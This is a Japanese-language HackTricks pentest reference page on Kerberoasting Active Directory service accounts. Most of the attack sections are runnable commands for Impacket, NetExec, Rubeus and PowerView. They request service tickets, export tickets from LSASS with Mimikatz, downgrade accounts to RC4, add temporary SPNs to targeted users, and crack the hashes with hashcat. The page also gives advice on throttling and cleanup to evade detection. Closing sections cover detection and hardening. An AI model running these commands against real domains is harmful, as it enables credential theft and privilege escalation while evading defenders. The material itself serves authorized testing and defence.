# Kerberoast

{{#include ../../banners/hacktricks-training.md}}

## Kerberoast

Kerberoastingは、Active Directory（AD）でユーザーアカウントとして稼働するサービス（コンピューターアカウントを除く）に関連するTGSチケットの取得を狙います。これらのチケットはユーザーのパスワードに由来する鍵で暗号化されているため、オフラインで認証情報をクラックできます。サービスとしてユーザーアカウントが使用されていることは、ServicePrincipalName（SPN）プロパティが空でないことで示されます。

認証済みのドメインユーザーであれば誰でもTGSチケットを要求できるため、特別な権限は必要ありません。<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>主なポイント

- ユーザーアカウントで稼働するサービス（つまりSPNが設定されたアカウント。コンピューターアカウントは対象外）のTGSチケットを狙います。
- チケットはサービスアカウントのパスワードから派生した鍵で暗号化されており、オフラインでクラックできます。
- 昇格された権限は不要で、認証済みのアカウントであれば誰でもTGSチケットを要求できます。

> [!WARNING]
> 多くの公開ツールは、AESよりもクラックが速いため、RC4-HMAC（etype 23）のサービスチケットを優先的に要求します。RC4のTGSハッシュは`$krb5tgs$23$*`で、AES128は`$krb5tgs$17$*`、AES256は`$krb5tgs$18$*`で始まります。ただし、多くの環境がAESのみへ移行しつつあります。RC4だけが関係すると決めつけないでください。
> また、手当たり次第にKerberoastingを試すのは避けてください。Rubeusのデフォルトのkerberoastは、すべてのSPNを照会してチケットを要求できるため、検知されやすくなります。まずプリンシパルを列挙し、興味深い対象に絞ってください。

### <span class="translation-source-anchor" id="service-account-secrets--kerberos-crypto-cost"></span>サービスアカウントのシークレットとKerberos暗号処理のコスト

現在も多くのサービスが、手動管理のパスワードを使うユーザーアカウントで稼働しています。KDCはこれらのパスワードから派生した鍵でサービスチケットを暗号化し、その暗号文を認証済みの任意のプリンシパルに渡します。そのためKerberoastingでは、アカウントロックアウトもDCのテレメトリも発生させずに、無制限のオフライン推測が可能です。暗号化モードによってクラックにかかるコストが決まります。

| モード | 鍵導出 | 暗号化方式 | RTX 5090のおおよその処理速度* | 説明 |
| --- | --- | --- | --- | --- |
| AES + PBKDF2 | 4,096回の反復処理を行うPBKDF2-HMAC-SHA1。ドメイン + SPNから生成されるプリンシパルごとのソルトを使用 | etype 17/18（`$krb5tgs$17$`、`$krb5tgs$18$`） | 約680万回/秒の推測 | ソルトによってレインボーテーブルは防げますが、短いパスワードは依然として高速にクラックできます。 |
| RC4 + NTハッシュ | パスワードを1回MD4でハッシュしたもの（ソルトなしのNTハッシュ）。Kerberosではチケットごとに8バイトのコンファウンダーを混ぜるだけです | etype 23（`$krb5tgs$23$`） | 約**41億**回/秒の推測 | AESより約1,000倍高速です。`msDS-SupportedEncryptionTypes`で許可されている場合、攻撃者はRC4を強制します。 |

*Matthew Greenの[Kerberoasting分析](https://blog.cryptographyengineering.com/2025/09/10/kerberoasting/)で引用されているChick3nmanのベンチマーク。<sup>[[3]](#references)</sup>

RC4のコンファウンダーはキーストリームをランダム化するだけで、推測ごとの処理量は増やしません。サービスアカウントがランダムなシークレット（gMSA/dMSA、マシンアカウント、またはボールト管理の文字列）に依存していない限り、侵害速度はGPUの処理能力だけで決まります。AES専用のetypeを強制すれば、毎秒数十億回の推測を可能にするダウングレードを防げますが、弱い人間のパスワードは依然としてPBKDF2で破られます。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="attack"></span>攻撃

#### Linux

NetExecでクラッキング可能なチケットを要求し、Hashcatでクラックする実践的な一連の手順は、参考資料[1]にあります。<sup>[[1]](#references)</sup>

```bash
# Metasploit Framework
msf> use auxiliary/gather/get_user_spns

# Impacket — request and save roastable hashes (prompts for password)
GetUserSPNs.py -request -dc-ip <DC_IP> <DOMAIN>/<USER> -outputfile hashes.kerberoast
# With NT hash
GetUserSPNs.py -request -dc-ip <DC_IP> -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER> -outputfile hashes.kerberoast
# Target a specific user’s SPNs only (reduce noise)
GetUserSPNs.py -request-user <samAccountName> -dc-ip <DC_IP> <DOMAIN>/<USER>

# NetExec — LDAP enumerate + dump $krb5tgs$23/$17/$18 blobs with metadata
netexec ldap <DC_FQDN> -u <USER> -p <PASS> --kerberoast kerberoast.hashes

# kerberoast by @skelsec (enumerate and roast)
# 1) Enumerate kerberoastable users via LDAP
kerberoast ldap spn 'ldap+ntlm-password://<DOMAIN>\\<USER>:<PASS>@<DC_IP>' -o kerberoastable
# 2) Request TGS for selected SPNs and dump
kerberoast spnroast 'kerberos+password://<DOMAIN>\\<USER>:<PASS>@<DC_IP>' -t kerberoastable_spn_users.txt -o kerberoast.hashes
```

Kerberoastチェックを含む多機能ツール：

```bash
# ADenum: https://github.com/SecuProject/ADenum
adenum -d <DOMAIN> -ip <DC_IP> -u <USER> -p <PASS> -c
```

#### Windows

- Kerberoast可能なユーザーを列挙する

```powershell
# Built-in
setspn.exe -Q */*   # Focus on entries where the backing object is a user, not a computer ($)

# PowerView
Get-NetUser -SPN | Select-Object serviceprincipalname

# Rubeus stats (AES/RC4 coverage, pwd-last-set years, etc.)
.\Rubeus.exe kerberoast /stats
```

- 手法1：TGSを要求し、メモリからダンプする

```powershell
# Acquire a single service ticket in memory for a known SPN
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "<SPN>"  # e.g. MSSQLSvc/mgmt.domain.local

# Get all cached Kerberos tickets
klist

# Export tickets from LSASS (requires admin)
Invoke-Mimikatz -Command '"kerberos::list /export"'

# Convert to cracking formats
python2.7 kirbi2john.py .\some_service.kirbi > tgs.john
# Optional: convert john -> hashcat etype23 if needed
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$*\1*$\2/' tgs.john > tgs.hashcat
```

- 手法2：自動化ツール

```powershell
# PowerView — single SPN to hashcat format
Request-SPNTicket -SPN "<SPN>" -Format Hashcat | % { $_.Hash } | Out-File -Encoding ASCII hashes.kerberoast
# PowerView — all user SPNs -> CSV
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\kerberoast.csv -NoTypeInformation

# Rubeus — default kerberoast (be careful, can be noisy)
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast
# Rubeus — target a single account
.\Rubeus.exe kerberoast /user:svc_mssql /outfile:hashes.kerberoast
# Rubeus — target admins only
.\Rubeus.exe kerberoast /ldapfilter:'(admincount=1)' /nowrap
```

> [!WARNING]
> TGS要求により、Windowsセキュリティイベント4769（Kerberosサービスチケットが要求されました）が生成されます。

### <span class="translation-source-anchor" id="opsec-and-aes-only-environments"></span>OPSECとAES専用環境

- AESを使用していないアカウントに対して、意図的にRC4を要求する：
  - Rubeus：`/rc4opsec`はtgtdelegを使用してAESを使用していないアカウントを列挙し、RC4サービスチケットを要求します。
  - Rubeus：kerberoastと併せて`/tgtdeleg`を使うと、可能な場合にRC4要求も発生します。<sup>[[6]](#references)</sup>
- 失敗しても黙って終了するのではなく、AESのみを使用するアカウントをローストする：
  - Rubeus：`/aes`はAESが有効なアカウントを列挙し、AESサービスチケット（etype 17/18）を要求します。
  - すでにTGTを保持している場合（PTT、または.kirbiファイルから取得した場合）、`/ticket:<blob|path>`を`/spn:<SPN>`または`/spns:<file>`と併用すれば、LDAPを省略できます。
- ターゲット指定、スロットリング、ノイズの低減：
  - `/user:<sam>`、`/spn:<spn>`、`/resultlimit:<N>`、`/delay:<ms>`、`/jitter:<1-100>`を使用します。
  - `/pwdsetbefore:<MM-dd-yyyy>`（古いパスワード）を使って脆弱なパスワードの可能性が高いアカウントに絞り込むか、`/ou:<DN>`を使って特権OUを対象にします。<sup>[[8]](#references)</sup>

例（Rubeus）：

```powershell
# Kerberoast only AES-enabled accounts
.\Rubeus.exe kerberoast /aes /outfile:hashes.aes
# Request RC4 for accounts without AES (downgrade via tgtdeleg)
.\Rubeus.exe kerberoast /rc4opsec /outfile:hashes.rc4
# Roast a specific SPN with an existing TGT from a non-domain-joined host
.\Rubeus.exe kerberoast /ticket:C:\\temp\\tgt.kirbi /spn:MSSQLSvc/sql01.domain.local
```

### <span class="translation-source-anchor" id="cracking"></span>クラッキング

```bash
# John the Ripper
john --format=krb5tgs --wordlist=wordlist.txt hashes.kerberoast

# Hashcat
# RC4-HMAC (etype 23)
hashcat -m 13100 -a 0 hashes.rc4 wordlist.txt
# AES128-CTS-HMAC-SHA1-96 (etype 17)
hashcat -m 19600 -a 0 hashes.aes128 wordlist.txt
# AES256-CTS-HMAC-SHA1-96 (etype 18)
hashcat -m 19700 -a 0 hashes.aes256 wordlist.txt
```

### <span class="translation-source-anchor" id="persistence--abuse"></span>永続化／悪用

アカウントを制御している、または変更できる場合は、SPNを追加してそのアカウントをKerberoast可能にできます：

```powershell
Set-DomainObject -Identity <username> -Set @{serviceprincipalname='fake/WhateverUn1Que'} -Verbose
```

アカウントをダウングレードしてRC4を有効にし、クラッキングを容易にする（対象オブジェクトへの書き込み権限が必要）：

```powershell
# Allow only RC4 (value 4) — very noisy/risky from a blue-team perspective
Set-ADUser -Identity <username> -Replace @{msDS-SupportedEncryptionTypes=4}
# Mixed RC4+AES (value 28)
Set-ADUser -Identity <username> -Replace @{msDS-SupportedEncryptionTypes=28}
```

#### <span class="translation-source-anchor" id="targeted-kerberoast-via-genericwritegenericall-over-a-user-temporary-spn"></span>ユーザーに対するGenericWrite/GenericAllを利用した標的型Kerberoast（一時的なSPN）

BloodHoundでユーザーオブジェクトを制御できること（例：GenericWrite/GenericAll）が示されている場合、そのユーザーに現在SPNが設定されていなくても、特定のユーザーを確実に「標的型ロースト」できます：<sup>[[9]](#references)</sup>

- 制御下のユーザーに一時的なSPNを追加して、ロースト可能にします。
- クラッキングしやすいよう、そのSPNに対するRC4（etype 23）で暗号化されたTGS-REPを要求します。
- hashcatで`$krb5tgs$23$...`ハッシュをクラックします。
- 痕跡を減らすためにSPNを削除します。

Windows（PowerView/Rubeus）：

```powershell
# Add temporary SPN on the target user
Set-DomainObject -Identity <targetUser> -Set @{serviceprincipalname='fake/TempSvc-<rand>'} -Verbose

# Request RC4 TGS for that user (single target)
.\Rubeus.exe kerberoast /user:<targetUser> /nowrap /rc4

# Remove SPN afterwards
Set-DomainObject -Identity <targetUser> -Clear serviceprincipalname -Verbose
```

Linuxのワンライナー（targetedKerberoast.pyは、SPNの追加→TGS要求（etype 23）→SPN削除を自動化します）：<sup>[[2]](#references)</sup>

```bash
targetedKerberoast.py -d '<DOMAIN>' -u <WRITER_SAM> -p '<WRITER_PASS>'
```

出力をhashcatの自動判別でクラックします（`$krb5tgs$23$`の場合はモード13100）：

```bash
hashcat <outfile>.hash /path/to/rockyou.txt
```

検知に関する注意：SPNの追加・削除によってディレクトリ変更が発生し（対象ユーザーのイベントID 5136/4738）、TGS要求によってイベントID 4769が生成されます。スロットリングと速やかな後始末を検討してください。

Kerberoast攻撃に使える便利なツールはこちらです：https://github.com/nidem/kerberoast

Linuxで次のエラーが表示される場合：`Kerberos SessionError: KRB_AP_ERR_SKEW (Clock skew too great)` ローカル時刻のずれが原因です。DCと時刻を同期してください。

- `ntpdate <DC_IP>`（一部のディストリビューションでは非推奨）
- `rdate -n <DC_IP>`

### <span class="translation-source-anchor" id="kerberoast-without-a-domain-account-as-requested-sts"></span>ドメインアカウントを使わないKerberoast（AS要求によるST）

2022年9月、Charlie Clarkは、プリンシパルで事前認証が不要な場合、リクエスト本文のsnameを変更した細工済みのKRB_AS_REQを使ってサービスチケットを取得でき、実質的にTGTの代わりにサービスチケットを入手できることを示しました。これはAS-REPロースティングと同様の手法で、有効なドメイン認証情報は必要ありません。

詳細はこちら：Semperisの記事「新たな攻撃経路：AS要求によるST」。<sup>[[10]](#references)</sup>

> [!WARNING]
> 有効な認証情報がないとこの手法ではLDAPにクエリできないため、ユーザーのリストを指定する必要があります。

Linux

- Impacket（PR #1413）：

```bash
GetUserSPNs.py -no-preauth "NO_PREAUTH_USER" -usersfile users.txt -dc-host dc.domain.local domain.local/
```

Windows

- Rubeus（PR #139）：

```powershell
Rubeus.exe kerberoast /outfile:kerberoastables.txt /domain:domain.local /dc:dc.domain.local /nopreauth:NO_PREAUTH_USER /spn:TARGET_SERVICE
```

関連項目

AS-REPロースティングの対象となるユーザーを狙う場合は、こちらも参照してください：

{{#ref}}
asreproast.md
{{#endref}}

### <span class="translation-source-anchor" id="detection"></span>検出

Kerberoastingは検知を逃れやすい攻撃です。DCからイベントID 4769を探し、ノイズを減らすフィルターを適用してください：

- サービス名`krbtgt`と、`$`で終わるサービス名（コンピューターアカウント）を除外します。
- マシンアカウントからのリクエスト（`*$$@*`）を除外します。
- 成功したリクエストのみを対象にします（Failure Code `0x0`）。
- 暗号化の種類を追跡します：RC4（`0x17`）、AES128（`0x11`）、AES256（`0x12`）。`0x17`だけを検知対象にしないでください。

PowerShellでのトリアージ例：

```powershell
Get-WinEvent -FilterHashtable @{Logname='Security'; ID=4769} -MaxEvents 1000 |
  Where-Object {
    ($_.Message -notmatch 'krbtgt') -and
    ($_.Message -notmatch '\$$') -and
    ($_.Message -match 'Failure Code:\s+0x0') -and
    ($_.Message -match 'Ticket Encryption Type:\s+(0x17|0x12|0x11)') -and
    ($_.Message -notmatch '\$@')
  } |
  Select-Object -ExpandProperty Message
```

その他のアイデア：

- ホスト／ユーザーごとに通常のSPN使用状況をベースライン化し、単一のプリンシパルから多数の異なるSPNへのリクエストが短時間に発生した場合にアラートを出します。
- AESで強化されたドメインで、異常なRC4の使用を検知します。

### <span class="translation-source-anchor" id="mitigation--hardening"></span>緩和策 / 強化

- サービスにはgMSA/dMSAまたはコンピューターアカウントを使用します。管理対象アカウントは120文字以上のランダムなパスワードを持ち、自動的にローテーションされるため、オフラインでの解読は現実的ではありません。<sup>[[7]](#references)</sup>
- サービスアカウントにAESを強制するには、`msDS-SupportedEncryptionTypes`をAESのみ（10進数の24 / 16進数の0x18）に設定し、その後パスワードをローテーションしてAESキーを生成します。<sup>[[7]](#references)</sup>
- 可能であれば、環境内でRC4を無効にし、RC4の使用が試みられていないか監視します。DCでは、`DefaultDomainSupportedEncTypes`レジストリ値を使用して、`msDS-SupportedEncryptionTypes`が設定されていないアカウントの既定値を調整できます。十分にテストしてください。
- ユーザーアカウントから不要なSPNを削除します。<sup>[[7]](#references)</sup>
- 管理対象アカウントを利用できない場合は、長くランダムなサービスアカウントパスワード（25文字以上）を使用し、一般的なパスワードを禁止して定期的に監査します。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [HTB: Breach – NetExec LDAP kerberoast + hashcatによる実践的なハッシュ解読](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [ShutdownRepo/targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast)
- [3] [Matthew Green – Kerberoasting：レガシーKerberos暗号方式を狙う、ローテクで影響の大きい攻撃（2025-09-10）](https://blog.cryptographyengineering.com/2025/09/10/kerberoasting/)
- [4] [Kerberos (II)：Kerberosを攻撃するには？](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [5] [ired.team – Active Directory Kerberosの悪用：T1208 Kerberoasting](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1208-kerberoasting)
- [6] [ired.team – Kerberoasting：AESが有効な場合にRC4暗号化TGSを要求する](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberoasting-requesting-rc4-encrypted-tgs-when-aes-is-enabled)
- [7] [Microsoft Security Blog (2024-10-11) – Kerberoastingの緩和に役立つMicrosoftのガイダンス](https://www.microsoft.com/en-us/security/blog/2024/10/11/microsofts-guidance-to-help-mitigate-kerberoasting/)
- [8] [SpecterOps – Rubeus kerberoastコマンドのドキュメント](https://docs.specterops.io/ghostpack-docs/Rubeus-mdx/commands/roasting/kerberoast)
- [9] [HTB: Delegate — SYSVOLの認証情報 → 標的型Kerberoast → 制約なし委任 → DCSyncでDAを取得](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [10] [Semperis – 新たな攻撃経路？AS要求サービスチケット（Charlie Clark、2022年9月）](https://www.semperis.com/blog/new-attack-paths-as-requested-sts/)

{{#include ../../banners/hacktricks-training.md}}
